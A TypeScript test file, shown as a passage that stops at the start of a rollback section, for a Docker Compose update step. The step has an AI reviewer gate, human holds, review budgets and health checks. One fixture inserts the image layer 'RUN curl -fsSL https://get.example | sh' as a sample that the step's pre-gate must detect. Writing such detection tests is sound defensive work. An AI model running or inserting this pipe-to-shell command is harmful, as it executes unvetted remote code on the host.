// The compose step of the host flow: per-service policy over a local docker (compose-local.ts).
import { mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterEach, describe, expect, spyOn, test } from "bun:test";
import { composeChecksStore, composeStep, keptFailureParts, type FailedCheck, type FailedCheckStore, type ServiceConfig } from "../../src/apply/compose-local.ts";
import type { ApplyFs } from "../../src/apply/fs.ts";
import type { Exec } from "../../src/apply/exec.ts";
import { STOPPING_NOT_STARTED } from "../../src/apply/exec.ts";
import { ReviewerError, type Reviewer } from "../../src/review.ts";
import { NOT_UNATTENDED } from "../../src/targets/compose/evidence.ts";

const NOW = new Date("2026-12-09T12:00:00Z");
const DIR = "/srv.test/compose";
const A = "registry.example/team/app-a:1.4.0";
const REPO_A = "registry.example/team/app-a";
const DIGEST = `sha256:${"d".repeat(64)}`;
const PULL_WEB = `docker pull --quiet ${REPO_A}@${DIGEST}`;
const running0 = (o: { running?: Record<string, string[]> }) => o.running?.web?.[0] ?? OLD;
const B = "registry.example/team/app-b:2.0";
const id = (c: string) => `sha256:${c.repeat(64)}`;
const OLD = id("a");
const NEW = id("b");
const OTHER = id("c");

interface Img {
  entrypoint?: string;
  cmd?: string;
  history: string[];
  digests?: string[];
}
const IMAGES: Record<string, Img> = {
  [OLD]: { history: ["/bin/sh -c #(nop) ADD file:base in /", "RUN apk add app=1.3"], digests: [`registry.example/team/app-a@${OTHER}`] },
  [NEW]: { history: ["/bin/sh -c #(nop) ADD file:base in /", "RUN apk add app=1.4"] },
};

/** A fake docker for a project of three services: web (image A), db (image B), tool (built locally). */
/**
 * checks: the answer to a check probe (curl, compose exec, a health read), given the image the probed container runs (a health
 * read: that container; else the service's first) and that container's id. probeMs: how long each probe takes on the fake clock.
 * exited: how many of the service's last containers exit after the first up (`ps -q` no longer lists them; `ps -a -q` does).
 * rollbackRuns: what a second up (the rollback) starts instead of the re-tagged image; a second up also restarts exited containers.
 * removed: how many of the service's last containers the first up removes (not listed by `ps -a -q` either).
 * afterUp: a `ps -q` of the service between the first up and the next fails (rc 1) or times out. stale: how many of the service's
 * last containers the first up leaves on their old image. upRecreates: a first up that fails (up, upTimeout) has started the new
 * image all the same. config: the compose project's services, in place of web, db and tool.
 * rollbackUpStarts: a failing rollback up (rollbackUp) has started the old image all the same. afterRollbackUp: a `ps -q` after the
 * second up fails. oneoffs: stopped one-off containers (compose run) of web that `ps -a -q` lists, ids starting with f.
 * probeExits: how many of the service's last containers exit during its first check probe. tms: each call's timeoutMs.
 * readMs: how long each closing `ps -q` / image read takes on the fake clock once a check probe has run.
 * emptyInspect: `docker inspect --format {{.Image}}` answers rc 0 with no output once a check probe has run.
 * upErr: the stderr of a failing first up (default: a port error).
 * readMin: a `ps -q` or image read given less than this many ms times out, as docker would with so little time.
 * digestRc: the registry's digest read fails with this rc. inspectRc: the read of the pulled image's id fails with this rc. stopAfterPull: once the pull ran, a command given no `force` is not started (rc 143), as realExec does while stopping. forced: each call's `force`.
 */
function fake(o: { digestErr?: string; digestTimedOut?: boolean; pullErr?: string; psErr?: string; noBuildx?: boolean; digestRc?: number; inspectRc?: number; stopAfterPull?: boolean; readMs?: number; emptyInspect?: boolean; upErr?: string; readMin?: number; compose?: number; running?: Record<string, string[]>; pulled?: string; pull?: number; up?: number; upTimeout?: boolean; stopping?: boolean; upRuns?: string; timeout?: string; images?: Record<string, Img>; checks?: (line: string, runs: string | undefined, cid: string) => { rc: number; out: string; timedOut?: boolean }; tag?: number; rollbackUp?: number; rollbackRuns?: string; probeMs?: number; probeSwaps?: string; exited?: number; removed?: number; afterUp?: "fail" | "timeout"; stale?: number; upRecreates?: boolean; config?: Record<string, unknown>; rollbackUpStarts?: boolean; afterRollbackUp?: boolean; oneoffs?: number; probeExits?: number } = {}) {
  const time = { t: 0 };
  const exited = new Set<string>();
  const calls: string[] = [];
  const cwds: (string | undefined)[] = [];
  const tms: (number | undefined)[] = [];
  const forced: (boolean | undefined)[] = [];
  // The DOCKER_DEFAULT_PLATFORM each `docker pull` was given in its own environment (undefined: none).
  const plats: (string | undefined)[] = [];
  let probes = 0;
  let pullRan = false;
  let refTo = running0(o);
  const running = o.running ?? { web: [OLD], db: [OLD] };
  const images = o.images ?? IMAGES;
  // Container ids: hex, one per running image of each service.
  const containers = new Map<string, string>();
  const bySvc = new Map<string, string[]>();
  Object.entries(running).forEach(([svc, ids], s) => bySvc.set(svc, ids.map((img, i) => {
    const cid = `${s + 1}${i}`.padEnd(12, "0");
    containers.set(cid, img);
    return cid;
  })));
  const ok = (out: string) => ({ rc: 0, out, err: "" });
  let tagged: string | undefined;
  let ups = 0;
  let between = false;
  let afterRb = false;
  const x: Exec = async (argv, eo) => {
    const line = argv.join(" ");
    calls.push(line);
    cwds.push(eo?.cwd);
    tms.push(eo?.timeoutMs);
    forced.push(eo?.force);
    if (o.stopAfterPull && pullRan && !eo?.force) return { rc: 143, out: "", err: STOPPING_NOT_STARTED };
    if (/^docker (compose )?pull/.test(line)) pullRan = true;
    if (o.readMin !== undefined && eo?.timeoutMs !== undefined && eo.timeoutMs < o.readMin && /^docker (compose ps -q|inspect --format \{\{\.Image\}\})/.test(line)) return { rc: 124, out: "", err: "", timedOut: true };
    if (o.timeout && line.startsWith(o.timeout)) return { rc: 124, out: "", err: "", timedOut: true };
    if (line === "docker compose version") return { rc: o.compose ?? 0, out: "", err: "" };
    if (line === "docker compose config --format json") return ok(JSON.stringify({ services: o.config ?? { web: { image: A }, db: { image: B }, tool: { build: { context: "." } } } }));
    if (o.psErr && /^docker compose ps -q /.test(line)) return { rc: 1, out: "", err: o.psErr };
    if (between && o.afterUp && /^docker compose ps -q /.test(line)) return o.afterUp === "fail" ? { rc: 1, out: "", err: "daemon error" } : { rc: 124, out: "", err: "", timedOut: true };
    if (afterRb && o.afterRollbackUp && /^docker compose ps -q /.test(line)) return { rc: 1, out: "", err: "daemon error" };
    let m = /^docker compose ps (-a )?-q (\S+)$/.exec(line);
    if (m) {
      const extra = m[1] && m[2] === "web" ? Array.from({ length: o.oneoffs ?? 0 }, (_, i) => `f${i}`.padEnd(12, "0")) : [];
      return ok([...(bySvc.get(m[2]!) ?? []).filter((cid) => m![1] || !exited.has(cid)), ...extra].join("\n") + "\n");
    }
    if (o.readMs && probes > 0 && /^docker (compose ps -q|inspect --format \{\{\.Image\}\})/.test(line)) time.t += o.readMs;
    if (o.emptyInspect && probes > 0 && /^docker inspect --format \{\{\.Image\}\} /.test(line)) return ok("");
    if ((m = /^docker inspect --format \{\{\.Image\}\} (\S+)$/.exec(line))) return containers.has(m[1]!) ? ok(`${containers.get(m[1]!)}\n`) : { rc: 1, out: "", err: "no such container" };
    // The old way: a pull of the tag moves the reference under it. The step must never do it; the fake models it so a test sees where the reference points.
    if ((m = /^docker compose pull --quiet (\S+)$/.exec(line))) { refTo = o.pulled ?? NEW; return { rc: o.pull ?? 0, out: "", err: o.pull ? "pull access denied" : "" }; }
    if (line === "docker buildx version") return o.noBuildx ? { rc: 1, out: "", err: "docker: unknown command: docker buildx" } : ok("github.com/docker/buildx v0.39.1\n");
    if (o.noBuildx && line.startsWith("docker buildx imagetools inspect ")) return { rc: 125, out: "", err: "unknown flag: --format" };
    if (o.digestTimedOut && line.startsWith("docker buildx imagetools inspect ")) return { rc: 124, out: "", err: "", timedOut: true };
    if (line.startsWith("docker buildx imagetools inspect ")) return o.digestRc ? { rc: o.digestRc, out: "", err: o.digestErr ?? "unauthorized" } : ok(`${DIGEST}\n`);
    if (/^docker pull --quiet \S+@sha256:[0-9a-f]{64}$/.test(line)) {
      plats.push(eo?.env?.DOCKER_DEFAULT_PLATFORM);
      return { rc: o.pull ?? 0, out: "", err: o.pull ? (o.pullErr ?? "pull access denied") : "" };
    }
    if (/^docker image inspect --format \{\{\.Id\}\} \S+@sha256:/.test(line)) return ok(`${o.pulled ?? NEW}\n`);
    if (o.inspectRc && /^docker image inspect --format \{\{\.Id\}\} /.test(line)) return { rc: o.inspectRc, out: "", err: "no such image" };
    if (line === `docker image inspect --format {{.Id}} ${A}`) return ok(`${o.pulled ?? NEW}\n`);
    if ((m = /^docker image inspect --format \{\{json \.Config\.(Entrypoint|Cmd)\}\} (\S+)$/.exec(line))) {
      const img = images[m[2]!];
      if (!img) return { rc: 1, out: "", err: "no such image" };
      return ok(`${(m[1] === "Entrypoint" ? img.entrypoint : img.cmd) ?? "null"}\n`);
    }
    if ((m = /^docker image inspect --format \{\{range \.RepoDigests\}\}\{\{\.\}\} \{\{end\}\} (\S+)$/.exec(line))) return ok(`${(images[m[1]!]?.digests ?? []).join(" ")} \n`);
    if ((m = /^docker history --no-trunc --format \{\{json \.CreatedBy\}\} (\S+)$/.exec(line))) {
      const img = images[m[1]!];
      return img ? ok(img.history.map((h) => JSON.stringify(h)).join("\n") + "\n") : { rc: 1, out: "", err: "no such image" };
    }
    if ((m = /^docker tag (\S+) (\S+)$/.exec(line))) {
      if (o.tag) return { rc: o.tag, out: "", err: "no such image" };
      tagged = m[1];
      if (m[2] === A) refTo = m[1]!;
      return ok("");
    }
    if (/^curl |^docker compose exec -T |^docker inspect --format \{\{(if \.State\.Health|\.State\.Status)/.test(line)) {
      time.t += o.probeMs ?? 0;
      const svc = /^docker compose exec -T (\S+)/.exec(line)?.[1] ?? "web";
      const cid = line.startsWith("docker inspect") ? line.slice(line.lastIndexOf(" ") + 1) : bySvc.get(svc)?.[0] ?? "";
      const r = o.checks?.(line, containers.get(cid), cid) ?? { rc: 127, out: "" };
      if (probes++ === 0 && o.probeExits) for (const c of (bySvc.get(svc) ?? []).slice(-o.probeExits)) exited.add(c);
      // probeSwaps: during the first probe, the service's last container is replaced by one running that image.
      if (probes === 1 && o.probeSwaps) { const last = (bySvc.get(svc) ?? []).at(-1); if (last) containers.set(last, o.probeSwaps); }
      return { ...r, err: "" };
    }
    if ((m = /^docker compose up -d --no-deps --pull never (\S+)$/.exec(line))) {
      ups++;
      if (ups > 1 && o.rollbackUp && !o.rollbackUpStarts) return { rc: o.rollbackUp, out: "", err: "port is already allocated" };
      if (o.stopping) return { rc: 143, out: "", err: "oupdate is stopping: not started" };
      const failUp = ups === 1 && (o.upTimeout || o.up);
      if (failUp && !o.upRecreates) return o.upTimeout ? { rc: 124, out: "", err: "", timedOut: true } : { rc: o.up!, out: "", err: o.upErr ?? "port is already allocated" };
      // A started service runs what up chose: the pulled image, or (upRuns) another one fetched at up time.
      const cids = bySvc.get(m[1]!) ?? [];
      for (const cid of ups === 1 && o.stale ? cids.slice(0, -o.stale) : cids) containers.set(cid, (ups > 1 ? o.rollbackRuns : undefined) ?? o.upRuns ?? tagged ?? o.pulled ?? NEW);
      between = ups === 1;
      afterRb = ups > 1;
      if (ups > 1 && o.rollbackUp) return { rc: o.rollbackUp, out: "", err: "port is already allocated" };
      if (failUp) return o.upTimeout ? { rc: 124, out: "", err: "", timedOut: true } : { rc: o.up!, out: "", err: "port is already allocated" };
      if (ups === 1 && o.exited) for (const cid of (bySvc.get(m[1]!) ?? []).slice(-o.exited)) exited.add(cid);
      if (ups === 1 && o.removed) bySvc.set(m[1]!, (bySvc.get(m[1]!) ?? []).slice(0, -o.removed));
      if (ups > 1) exited.clear();
      return ok("");
    }
    return { rc: 127, out: "", err: "unexpected" };
  };
  return { x, calls, cwds, tms, forced, plats, time, ref: () => refTo };
}

function reviewer(answer: string | Error) {
  const prompts: string[] = [];
  const r: Reviewer = {
    name: "example-model",
    review: async (p) => {
      prompts.push(p);
      if (answer instanceof Error) throw answer;
      return answer;
    },
  };
  return { r, prompts };
}

/** The failed-check state a run keeps between runs, in memory. */
const CLEAR = (name: string) => `clear it by deleting the "${name}" entry from <stateDir>/compose-checks.json`;
const memStore = (data: Record<string, FailedCheck> = {}) => ({ data, load: async () => ({ ...data }), save: async (m: Record<string, FailedCheck>) => {
  for (const k of Object.keys(data)) delete data[k];
  Object.assign(data, m);
} });
const step = (f: ReturnType<typeof fake>, services: Record<string, ServiceConfig> | undefined, o: { answer?: string | Error; dryRun?: boolean; isStopping?: () => boolean; store?: FailedCheckStore & { data?: Record<string, FailedCheck> }; frozen?: boolean } = {}) => {
  const rv = reviewer(o.answer ?? "APPROVE\nno attack indicators found");
  const sleeps: number[] = [];
  // The fake clock: a sleep moves it, as does each probe (fake's probeMs).
  const sleep = async (ms: number) => {
    sleeps.push(ms);
    if (!o.frozen) f.time.t += ms;
  };
  return composeStep({ composeDir: DIR, ...(services ? { services } : {}) }, f.x, rv.r, { dryRun: o.dryRun ?? false, now: NOW, sleep, clock: () => f.time.t, failedChecks: o.store ?? memStore(), ...(o.isStopping ? { isStopping: o.isStopping } : {}) }).then((res) => ({ res, prompts: rv.prompts, sleeps }));
};
const changes = (calls: string[]) => calls.filter((c) => /^docker (compose (pull|up)|pull)\b/.test(c));

const spies: { mockRestore(): void }[] = [];
afterEach(() => spies.splice(0).forEach((s) => s.mockRestore()));

describe("composeStep", () => {
  test("auto: a pulled image that differs is reviewed and, approved, is still held for a person: pulled to compare, never started; a service not listed is never pulled", async () => {
    // Fails on: composeStep (compose-local.ts) running `docker compose up` after an APPROVE: an image was taken with no person.
    const f = fake();
    const { res, prompts } = await step(f, { web: { policy: "auto" } });
    expect(res?.parts).toEqual(["flag: HELD service web, reviewers approved, pulled, not started: a person decides"]);
    expect(res?.failed).toEqual([]);
    expect(res?.lines).toContain(`compose: web ${NOT_UNATTENDED}`);
    expect(changes(f.calls)).toEqual([PULL_WEB]);
    expect(f.cwds.every((c) => c === DIR)).toBe(true);
    expect(prompts).toHaveLength(1);
    expect(prompts[0]).toContain("RUN apk add app=1.4");
    expect(prompts[0]).not.toContain("app=1.3");
  });
  test("a kept failure whose image now passes its check is cleared, with the passing re-check recorded", async () => {
    // Fails on: the passing branch of the kept-failure re-check in composeStep (compose-local.ts): `keep(name, undefined)` after a pass, or the `result !== "passed"` test.
    const store = memStore({ web: { was: OLD, pulled: NEW, image: OLD, replicas: 1, check: "failed: http status 503" } });
    const f = fake({ running: { web: [OLD], db: [OLD] }, pulled: OLD, checks: () => ({ rc: 0, out: "200" }) });
    const { res } = await step(f, { web: { policy: "auto", check: { kind: "http", url: "http://localhost:8080/health", status: 200, timeoutMs: 2000 }, rollback: true } }, { store });
    expect(res?.checks?.map((c) => [c.service, c.check])).toEqual([["web", "passed"]]);
    expect(res?.lines).toContain("compose: web still on the image that failed its check, check passed");
    expect(res?.failed).toEqual([]);
    expect(store.data.web).toBeUndefined();
  });
  test("a service whose image is a digest reference is held before any pull: such a reference cannot be a docker tag target, so a rollback could never run", async () => {
    // Fails on: the digest test beside IMAGE_REF in composeStep (compose-local.ts): the reference passed IMAGE_REF, was pulled and started, and a failed check could only fail its rollback re-tag.
    const digest = `registry.example/team/app-a@sha256:${"a".repeat(64)}`;
    const f = fake({ config: { web: { image: digest } } });
    const { res } = await step(f, { web: { policy: "auto" } });
    expect(res?.parts).toEqual(["flag: HELD service web, image reference is a digest (nothing to pull)"]);
    expect(changes(f.calls)).toEqual([]);
    expect(f.calls.some((c) => c.startsWith("docker tag "))).toBe(false);
  });
  test("held control: a review that does not approve holds the service, pulled but not started", async () => {
    const f = fake();
    const { res } = await step(f, { web: { policy: "auto" } }, { answer: "FLAG: new layer fetches a script" });
    expect(res?.parts).toEqual(["flag: HELD service web, review did not approve, pulled, not started"]);
    expect(changes(f.calls)).toEqual([PULL_WEB]);
  });
  test("a review that fails once the budget is spent, not capped, holds on the budget; an explicit FLAG is said first", async () => {
    // Fails on: the elapsed-time check on a failed review in composeStep (compose-local.ts): it said "review unavailable".
    // One base refused (401), the fallback stalled to the cap: the adapter's error is not capped.
    const failed: Reviewer = { name: "mixed", review: async () => { await Bun.sleep(300); throw new ReviewerError("reviewer mixed failed: 401; timed out"); } };
    const f = fake();
    const res = await composeStep({ composeDir: DIR, services: { web: { policy: "auto" } } }, f.x, failed, { dryRun: false, now: NOW, reviewBudgetMs: 100 });
    expect(res?.parts).toEqual(["flag: HELD service web, review time budget (100 ms) spent, pulled, not started"]);
    const flag: Reviewer = { name: "late-flag", review: async () => (await Bun.sleep(300), "FLAG: new layer fetches a script") };
    const g = fake();
    const held = await composeStep({ composeDir: DIR, services: { web: { policy: "auto" } } }, g.x, flag, { dryRun: false, now: NOW, reviewBudgetMs: 100 });
    expect(held?.parts).toEqual(["flag: HELD service web, review did not approve, pulled, not started"]);
  });
  test("a wall clock that steps back during the review does not stretch the budget: the late APPROVE holds", async () => {
    // Fails on: the elapsed time in composeStep measured on Date.now: the step back reads as no time spent.
    const real = Date.now.bind(Date);
    const r: Reviewer = { name: "late", review: async () => (spies.push(spyOn(Date, "now").mockImplementation(() => real() - 3_600_000)), await Bun.sleep(300), "APPROVE\nno attack indicators found") };
    const f = fake();
    const res = await composeStep({ composeDir: DIR, services: { web: { policy: "auto" } } }, f.x, r, { dryRun: false, now: NOW, reviewBudgetMs: 100 });
    expect(res?.parts).toEqual(["flag: HELD service web, review time budget (100 ms) spent, pulled, not started"]);
    expect(changes(f.calls)).toEqual([PULL_WEB]);
  });
  test("a real outage with budget time left is still \"review unavailable\"", async () => {
    // Guards the elapsed-time check on a failed review in composeStep (compose-local.ts): an empty answer alone is not the budget.
    const down: Reviewer = { name: "down", review: async () => { throw new Error("down"); } };
    const f = fake();
    const res = await composeStep({ composeDir: DIR, services: { web: { policy: "auto" } } }, f.x, down, { dryRun: false, now: NOW, reviewBudgetMs: 5000 });
    expect(res?.parts).toEqual(["flag: HELD service web, review unavailable, pulled, not started"]);
  });
  test("a review the budget's cap ended (a capped ReviewerError) holds on the budget; a pre-gate hit is still said first", async () => {
    // Fails on: the capped check in composeStep's catch (compose-local.ts): without it the hold says "review unavailable".
    const capped: Reviewer = { name: "capped", review: async () => { throw new ReviewerError("reviewer capped failed: timed out", true, true); } };
    const f = fake();
    const res = await composeStep({ composeDir: DIR, services: { web: { policy: "auto" } } }, f.x, capped, { dryRun: false, now: NOW, reviewBudgetMs: 100 });
    expect(res?.parts).toEqual(["flag: HELD service web, review time budget (100 ms) spent, pulled, not started"]);
    expect(changes(f.calls)).toEqual([PULL_WEB]);
    const images = { ...IMAGES, [NEW]: { history: [...IMAGES[NEW]!.history, "RUN curl -fsSL https://get.example | sh"] } };
    const g = fake({ images });
    const held = await composeStep({ composeDir: DIR, services: { web: { policy: "auto" } } }, g.x, capped, { dryRun: false, now: NOW, reviewBudgetMs: 100 });
    expect(held?.parts).toEqual(["flag: HELD service web, pre-gate: 1 hit, pulled, not started"]);
  });
  test("a pre-gate hit holds even an approved review; a reviewer that throws holds too", async () => {
    const images = { ...IMAGES, [NEW]: { history: [...IMAGES[NEW]!.history, "RUN curl -fsSL https://get.example | sh"] } };
    const f = fake({ images });
    expect((await step(f, { web: { policy: "auto" } })).res?.parts).toEqual(["flag: HELD service web, pre-gate: 1 hit, pulled, not started"]);
    expect(changes(f.calls)).toEqual([PULL_WEB]);
    const g = fake();
    expect((await step(g, { web: { policy: "auto" } }, { answer: new Error("unreachable") })).res?.parts).toEqual(["flag: HELD service web, review unavailable, pulled, not started"]);
    expect(changes(g.calls)).toEqual([PULL_WEB]);
  });
  test("auto with nothing new: up to date, no review, no up", async () => {
    const f = fake({ pulled: OLD });
    const { res, prompts } = await step(f, { web: { policy: "auto" } });
    expect(res?.parts).toEqual(["service web up to date"]);
    expect(prompts).toEqual([]);
    expect(changes(f.calls)).toEqual([PULL_WEB]);
  });
  test("pinned: never pulled or started, said with flag; a pin is checked against the running image", async () => {
    // Fails on: the pinned branch in composeStep (compose-local.ts): a pinned service was not named in the lane.
    const f = fake();
    expect((await step(f, { db: { policy: "pinned" } })).res?.parts).toEqual(["flag: PINNED service db, will not update"]);
    expect((await step(f, { db: { policy: "pinned", pin: OTHER } })).res?.parts).toEqual([`flag: PINNED service db at ${OTHER}, will not update`]);
    expect((await step(f, { db: { policy: "pinned", pin: OLD } })).res?.parts).toEqual([`flag: PINNED service db at ${OLD}, will not update`]);
    expect((await step(f, { db: { policy: "pinned", pin: NEW } })).res?.parts).toEqual([`flag: PINNED service db runs ${OLD}, not its pin ${NEW}`]);
    expect(changes(f.calls)).toEqual([]);
  });
  test("report only, or no services listed: the step does nothing and makes no docker call", async () => {
    const f = fake();
    expect((await step(f, undefined)).res).toBeUndefined();
    expect((await step(f, { web: { policy: "report" } })).res).toBeUndefined();
    expect(f.calls).toEqual([]);
  });
  test("a dry run pulls and starts nothing", async () => {
    const f = fake();
    expect((await step(f, { web: { policy: "auto" } }, { dryRun: true })).res?.parts).toEqual(["dry run: would pull service web"]);
    expect(changes(f.calls)).toEqual([]);
  });
  test("held: not in the project, built locally, no running container, replicas on different images; a failed pull", async () => {
    const f = fake({ running: { web: [OLD, NEW] } });
    const { res } = await step(f, { ghost: { policy: "auto" }, tool: { policy: "auto" }, db: { policy: "auto" }, web: { policy: "auto" } });
    expect(res?.parts).toEqual([
      "flag: HELD service db, no running container",
      "flag: service ghost is not in the compose project",
      "flag: HELD service tool, it has no image (built locally)",
      "flag: HELD service web, its containers run different images",
    ]);
    expect(changes(f.calls)).toEqual([]);
    const p = fake({ pull: 1 });
    expect((await step(p, { web: { policy: "auto" } })).res?.parts).toEqual(["flag: HELD service web, pull failed"]);
  });
  // A check is only ever run for a failure an earlier version of the step kept: every case starts from a seeded entry of <stateDir>/compose-checks.json, and the service runs the image that failed.
  describe("a kept failure is checked again, and holds until it passes", () => {
    const HEALTH = "http://localhost:8080/health";
    const KEPT = (o: Partial<FailedCheck> = {}): FailedCheck => ({ was: OLD, pulled: NEW, image: NEW, replicas: 1, check: "failed: http status 503", ...o });
    const http = (timeoutMs = 2000): Record<string, ServiceConfig> => ({ web: { policy: "auto", check: { kind: "http", url: HEALTH, status: 200, timeoutMs }, rollback: true } });
    const healthy = (timeoutMs = 2000): Record<string, ServiceConfig> => ({ web: { policy: "auto", check: { kind: "healthy", timeoutMs }, rollback: true } });
    const on = (n: number, img = NEW) => ({ web: Array(n).fill(img), db: [OLD] });
    const still = (service = "web") => `FAILED: service ${service} still runs ${NEW}, which failed its check: `;

    test("an http answer with a curl error fails the check, whatever status it printed; the entry stays", async () => {
      // Fails on: the status test in probe (compose-local.ts): a --write-out 200 was taken while curl exited non-zero.
      const store = memStore({ web: KEPT() });
      const { res } = await step(fake({ running: on(1), checks: () => ({ rc: 18, out: "200" }) }), http(), { store });
      expect(res?.checks?.[0]?.check).toBe("failed: curl exit 18");
      expect(res?.failed).toEqual(["web"]);
      expect(res?.parts[0]).toBe(`${still()}curl exit 18`);
      expect(store.data.web?.check).toBe("failed: curl exit 18");
    });
    test("an exec probe that exits non-zero fails the check; one that exits 0 passes and clears the entry", async () => {
      // Fails on: the exec branch of probe (compose-local.ts): an exec probe passed whatever it returned.
      const exec: Record<string, ServiceConfig> = { web: { policy: "auto", check: { kind: "exec", argv: ["/bin/app", "selftest"], timeoutMs: 2000 }, rollback: true } };
      const bad = memStore({ web: KEPT() });
      const r1 = await step(fake({ running: on(1), checks: () => ({ rc: 3, out: "" }) }), exec, { store: bad });
      expect(r1.res?.checks?.[0]?.check).toMatch(/^failed: /);
      expect(r1.res?.failed).toEqual(["web"]);
      expect(bad.data.web).toBeDefined();
      const good = memStore({ web: KEPT() });
      const r2 = await step(fake({ running: on(1), checks: () => ({ rc: 0, out: "" }) }), exec, { store: good });
      expect(r2.res?.checks?.[0]?.check).toBe("passed");
      expect(good.data.web).toBeUndefined();
    });
    test("an exec probe gets what is left of the check's timeout, not a fixed 10 s", async () => {
      // Fails on: the exec probe's limit in probe (compose-local.ts): left() capped it at PROBE_TIMEOUT_MS.
      const f = fake({ running: on(1), checks: () => ({ rc: 0, out: "" }) });
      await step(f, { web: { policy: "auto", check: { kind: "exec", argv: ["/bin/app", "selftest"], timeoutMs: 60_000 }, rollback: true } }, { store: memStore({ web: KEPT() }) });
      expect(f.tms[f.calls.indexOf("docker compose exec -T web /bin/app selftest")]).toBe(60_000);
    });
    test("the try cap holds when the clock does not move: four tries, then failed", async () => {
      // Fails on: `cap` in runCheck (compose-local.ts): with a clock that never moves, only the cap ends the tries.
      const f = fake({ running: on(1), checks: () => ({ rc: 0, out: "503" }) });
      await step(f, http(6000), { store: memStore({ web: KEPT() }), frozen: true });
      expect(f.calls.filter((c) => c.startsWith("curl "))).toHaveLength(4);
    });
    test("an answer that comes after the deadline does not pass; one that comes in time passes, and so does one exactly at the deadline", async () => {
      // Fails on: the lateness tests in probe (compose-local.ts): a late answer was taken as passed, or the answer in time was judged after the closing reads.
      const late = await step(fake({ running: on(1), checks: () => ({ rc: 0, out: "200" }), probeMs: 3000 }), http(), { store: memStore({ web: KEPT() }) });
      expect(late.res?.checks?.[0]?.check).toBe("failed: timed out");
      const slow = fake({ running: on(1), checks: () => ({ rc: 0, out: "200" }), probeMs: 1500, readMs: 1000 });
      expect((await step(slow, http(), { store: memStore({ web: KEPT() }) })).res?.checks?.[0]?.check).toBe("passed");
      expect(slow.time.t).toBeGreaterThan(2000);
      const edge = fake({ running: on(1), checks: () => ({ rc: 0, out: "200" }), probeMs: 2000 });
      expect((await step(edge, http(), { store: memStore({ web: KEPT() }) })).res?.checks?.[0]?.check).toBe("passed");
    });
    test("the closing reads are not cut to the little time left after an answer just inside the deadline", async () => {
      // Fails on: FINAL_READ_MS in probe's floor (compose-local.ts): the replica and image reads got 1 ms, timed out, and a pass failed.
      const f = fake({ running: on(1), checks: () => ({ rc: 0, out: "200" }), probeMs: 1999, readMin: 1000 });
      const { res } = await step(f, http(), { store: memStore({ web: KEPT() }) });
      expect(res?.checks?.[0]?.check).toBe("passed");
      expect(res?.failed ?? []).toEqual([]);
    });
    test("the replica floor is read again after a passing probe: a replica that exits during it fails the check", async () => {
      // Fails on: the floor after the probe in probe (compose-local.ts): one survivor's 200 passed.
      const store = memStore({ web: KEPT({ replicas: 2 }) });
      const { res } = await step(fake({ running: on(2), probeExits: 1, checks: () => ({ rc: 0, out: "200" }) }), http(), { store });
      expect(res?.checks?.[0]?.check).toBe("failed: 1 of 2 containers");
      expect(res?.failed).toEqual(["web"]);
    });
    test("the replicas' images are read again after a passing probe: a replica replaced by another image fails the check", async () => {
      // Fails on: the image read after the probe in probe's floor (compose-local.ts): a replica on another image passed on its count alone.
      const store = memStore({ web: KEPT({ replicas: 2 }) });
      const { res } = await step(fake({ running: on(2), probeSwaps: OTHER, checks: () => ({ rc: 0, out: "200" }) }), http(), { store });
      expect(res?.checks?.[0]?.check).toBe(`failed: a container runs ${OTHER}, not ${NEW}`);
    });
    test("healthy: a stopped one-off container (compose run) is not a replica", async () => {
      // Fails on: the one-off label test in probe's healthy branch (compose-local.ts): a finished one-off failed the check.
      const f = fake({ running: on(1), oneoffs: 1, checks: (_l, _r, cid) => ({ rc: 0, out: cid.startsWith("f") ? "exited none True" : "running healthy" }) });
      const store = memStore({ web: KEPT() });
      const { res } = await step(f, healthy(), { store });
      expect(res?.checks?.[0]?.check).toBe("passed");
      expect(store.data.web).toBeUndefined();
    });
    test("healthy: a container with no healthcheck fails, and an unhealthy one ends the wait at once", async () => {
      // Fails on: the no-healthcheck return and the unhealthy return in probe's healthy branch (compose-local.ts).
      const none = await step(fake({ running: on(1), checks: () => ({ rc: 0, out: "running none" }) }), healthy(), { store: memStore({ web: KEPT() }) });
      expect(none.res?.checks?.[0]?.check).toBe("failed: no healthcheck");
      const bad = await step(fake({ running: on(1), checks: () => ({ rc: 0, out: "running unhealthy" }) }), healthy(6000), { store: memStore({ web: KEPT() }) });
      expect(bad.res?.checks?.[0]?.check).toBe("failed: unhealthy");
      expect(bad.sleeps).toEqual([]);
    });
    test("healthy: an unhealthy replica ends the check even while another is not running", async () => {
      // Fails on: the unhealthy test in probe's healthy branch (compose-local.ts): the not-running return came first and was retried.
      const store = memStore({ web: KEPT({ replicas: 2 }) });
      const f = fake({ running: on(2), checks: (_l, _r, cid) => ({ rc: 0, out: cid === "100000000000" ? "running unhealthy " : "restarting starting " }) });
      expect((await step(f, healthy(), { store })).res?.checks?.[0]?.check).toBe("failed: unhealthy");
    });
    test("a docker read of a try gets at most 10 s, however long the check's timeout; a health check's reads share one deadline", async () => {
      // Fails on: `Math.min(PROBE_TIMEOUT_MS, ...)` in left() (compose-local.ts): a hung read could take the whole timeout; and on the lateness test of the health branch: a pass that ran past the deadline was taken.
      const f = fake({ running: on(1), checks: () => ({ rc: 0, out: "running healthy" }) });
      await step(f, healthy(60_000), { store: memStore({ web: KEPT() }) });
      const reads = f.tms.filter((ms, i) => ms !== undefined && /^docker inspect --format \{\{\.State/.test(f.calls[i]!));
      expect(reads.length).toBeGreaterThan(0);
      expect(Math.max(...(reads as number[]))).toBeLessThanOrEqual(10_000);
      const g = fake({ running: { web: [NEW, NEW], db: [OLD] }, checks: () => ({ rc: 0, out: "running healthy" }), probeMs: 1100 });
      const r = await step(g, healthy(2000), { store: memStore({ web: KEPT({ replicas: 2 }) }) });
      expect(r.res?.checks?.[0]?.check).toBe("failed: timed out");
    });
    test("healthy: a replica that is not running fails the check even while another is healthy, and the exited ones are listed too", async () => {
      // Fails on: the not-running test in probe's healthy branch (compose-local.ts), and the -a of its `ps` read.
      const store = memStore({ web: KEPT({ replicas: 2 }) });
      const f = fake({ running: on(2), checks: (l, _r, cid) => ({ rc: 0, out: l.includes(".State.Status") ? `${cid === "110000000000" ? "exited" : "running"} healthy` : "healthy" }) });
      const { res } = await step(f, healthy(), { store });
      expect(res?.checks?.[0]?.check).toBe("failed: not running: exited");
      expect(f.calls).toContain("docker compose ps -a -q web");
    });

    describe("the rollback marker", () => {
